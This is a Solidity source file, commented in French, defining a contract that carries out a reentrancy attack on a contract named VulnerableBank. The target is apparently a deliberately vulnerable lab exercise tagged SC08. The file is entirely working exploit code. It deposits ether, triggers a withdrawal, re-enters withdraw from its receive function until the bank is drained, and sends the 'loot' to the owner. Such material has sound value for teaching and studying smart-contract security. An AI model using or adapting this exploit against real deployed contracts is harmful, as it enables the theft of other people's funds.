// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

/// @title ReentrancyAttacker — exploite VulnerableBank (SC08)
contract ReentrancyAttacker {
    IBank public immutable bank;
    address public immutable owner;
    uint256 public stake;
    uint256 public reentries;

    error NotOwner();

    constructor(address bank_) {
        bank = IBank(bank_);
        owner = msg.sender;
    }

    /// @notice Dépose msg.value puis déclenche le retrait ré-entrant.
    function attack() external payable {
        if (msg.sender != owner) revert NotOwner();
        stake = msg.value;
        bank.deposit{value: msg.value}();
        bank.withdraw();
        // Rapatrie le butin vers l'attaquant
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    receive() external payable {
        if (address(bank).balance >= stake) {
            reentries++;
            bank.withdraw();
        }
    }
}
